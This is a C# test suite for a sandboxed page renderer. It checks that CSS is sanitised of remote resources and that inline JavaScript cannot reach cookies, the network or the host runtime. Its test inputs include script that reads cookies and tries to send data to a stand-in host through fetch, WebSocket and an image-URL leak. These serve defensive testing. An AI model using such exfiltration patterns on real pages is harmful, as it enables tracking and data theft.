using TORB;
using System.Diagnostics;

internal static class PageExecutionTests
{
    private static int passed;
    private static void Check(bool isValid, string message)
    {
        if (!isValid)
            throw new Exception(message);
        passed++;
        Console.WriteLine("PASS " + message);
    }
    private static string Body(TextPage page) => string.Concat(page.Spans.Select(span => span.Text));
    internal static async Task Run()
    {
        using var network = new PageNetworkProbe();
        const string address = "https://example.com/page";
        const string html = "<style>@import url(https://external.invalid/site.css); @font-face{font-family:remote;src:url(https://external.invalid/font)} .article {color:rgb(230,20,40);font-size:24px;letter-spacing:2px;line-height:2;position:fixed;background-image:url(https://external.invalid/track)} .hidden{display:none}</style><article class='article' id='article'>ORIGINAL</article><p class='hidden'>CSS-HIDDEN</p><script>document.getElementById('article').textContent='JS-CONTENT';</script>";
        var original = PageParser.Parse(html, address);
        Check(Body(original).Contains("ORIGINAL") && Body(original).Contains("CSS-HIDDEN"), "default display executes neither CSS nor JS");
        var css = await PageExecution.PrepareAsync(original, new(true, false), CancellationToken.None);
        var styled = css.Spans.First(span => span.Text.Contains("ORIGINAL"));
        Check(css.IsCssEnabled && !css.IsScriptEnabled && styled.Site?.Color.R == 230 && styled.Site.FontSize == 18 && styled.Site.LetterSpacing == 1.5m, "CSS ON applies actual safe local colors, size and spacing");
        Check(!Body(css).Contains("CSS-HIDDEN"), "CSS ON honors local display:none");
        string sanitized = SafePageCss.Sanitize(html);
        Check(!sanitized.Contains("@import") && !sanitized.Contains("@font-face") && !sanitized.Contains("background-image") && !sanitized.Contains("position:"), "CSS removes remote resources and overlay positioning before style evaluation");
        var plain = await PageExecution.PrepareAsync(css, new(false, false), CancellationToken.None);
        Check(Body(plain).Contains("CSS-HIDDEN") && !plain.IsCssEnabled, "CSS OFF restores captured HTML without fetching again");
        var scripted = await PageExecution.PrepareAsync(original, new(false, true), CancellationToken.None);
        Check(Body(scripted).Contains("JS-CONTENT") && !Body(scripted).Contains("ORIGINAL") && scripted.IsScriptEnabled, "JS ON actually executes inline DOM changes");
        var restored = await PageExecution.PrepareAsync(scripted, new(false, false), CancellationToken.None);
        Check(Body(restored).Contains("ORIGINAL") && !restored.IsScriptEnabled, "JS OFF restores the original captured document");
        var both = await PageExecution.PrepareAsync(scripted, new(true, true), CancellationToken.None);
        Check(Body(both).Contains("JS-CONTENT") && both.IsCssEnabled && both.IsScriptEnabled, "CSS toggle preserves current JS snapshot without executing scripts again");
        var selected = PageSections.Select(both, "article");
        Check(selected.IsCssEnabled && selected.IsScriptEnabled && Body(selected).Contains("JS-CONTENT"), "scoped views preserve explicit CSS and JS options");
        string protectedHtml = "<script src='https://external.invalid/code.js'>document.body.textContent='BAD';</script><p id='result'>SAFE</p><script>document.cookie='secret=1'; document.getElementById('result').textContent='cookie='+document.cookie+';clr='+typeof System; for(const name of ['fetch','XMLHttpRequest','WebSocket','Worker','setTimeout','setInterval']){try{globalThis[name]('https://external.invalid/track');document.getElementById('result').textContent+=';FAIL-'+name}catch(e){document.getElementById('result').textContent+=';blocked-'+name}} var image=document.createElement('img');image.src='https://external.invalid/leak?value=secret';document.body.appendChild(image);</script>";
        var protectedPage = await PageExecution.PrepareAsync(PageParser.Parse(protectedHtml, address), new(false, true), CancellationToken.None);
        string protectedBody = Body(protectedPage);
        Check(protectedBody.Contains("cookie=;clr=undefined") && !protectedBody.Contains("FAIL-") && !protectedBody.Contains("BAD"), "script globals expose neither cookies nor CLR and external script content never executes");
        foreach (string method in new[] { "fetch", "XMLHttpRequest", "WebSocket", "Worker", "setTimeout", "setInterval" })
            Check(protectedBody.Contains("blocked-" + method), method + " is unavailable to inline page code");
        Check(!protectedPage.Spans.Any(span => span.Media != null) && !protectedPage.SourceHtml!.Contains("leak?value"), "JS-created media cannot trigger the native page-media downloader");
        var ready = await PageExecution.PrepareAsync(PageParser.Parse("<p id='out'>WAIT</p><script>document.addEventListener('DOMContentLoaded',function(){document.getElementById('out').textContent='READY';});</script>", address), new(false, true), CancellationToken.None);
        Check(Body(ready).Contains("READY"), "bounded DOMContentLoaded handlers produce the readable snapshot");
        Check(network.Requests.IsEmpty, "CSS and inline JS cause no DNS resolution, socket connections or HTTP requests");
        var clock = Stopwatch.StartNew();
        try
        {
            await InlinePageScript.ExecuteAsync("<p>old</p><script>while(true){}</script>", address, CancellationToken.None);
            throw new Exception("Infinite JS escaped limits");
        }
        catch (InvalidDataException) { Check(clock.Elapsed < TimeSpan.FromSeconds(4), "infinite inline JS terminates within bounded execution time"); }
        using var cancel = new CancellationTokenSource();
        cancel.Cancel();
        try
        {
            await InlinePageScript.ExecuteAsync("<script>while(true){}</script>", address, cancel.Token);
            throw new Exception("Cancelled JS executed");
        }
        catch (OperationCanceledException) { Check(true, "cancelled execution never produces a result"); }
        var unsafeResult = PageParser.Parse("<main id='out'>safe</main><script>document.getElementById('out').innerHTML='<a href=\"http://legacy.example/new\">new</a>';</script>", address);
        try
        {
            await PageExecution.PrepareAsync(unsafeResult, new(false, true), CancellationToken.None);
            throw new Exception("JS bypassed HTTP review");
        }
        catch (HttpReferenceReviewRequiredException review) { Check(review.References.Contains("http://legacy.example/new"), "HTTP links created by inline JS require a new user review"); }
        Console.WriteLine($"RESULT {passed} restricted CSS/inline-JS checks passed without external requests");
    }
}
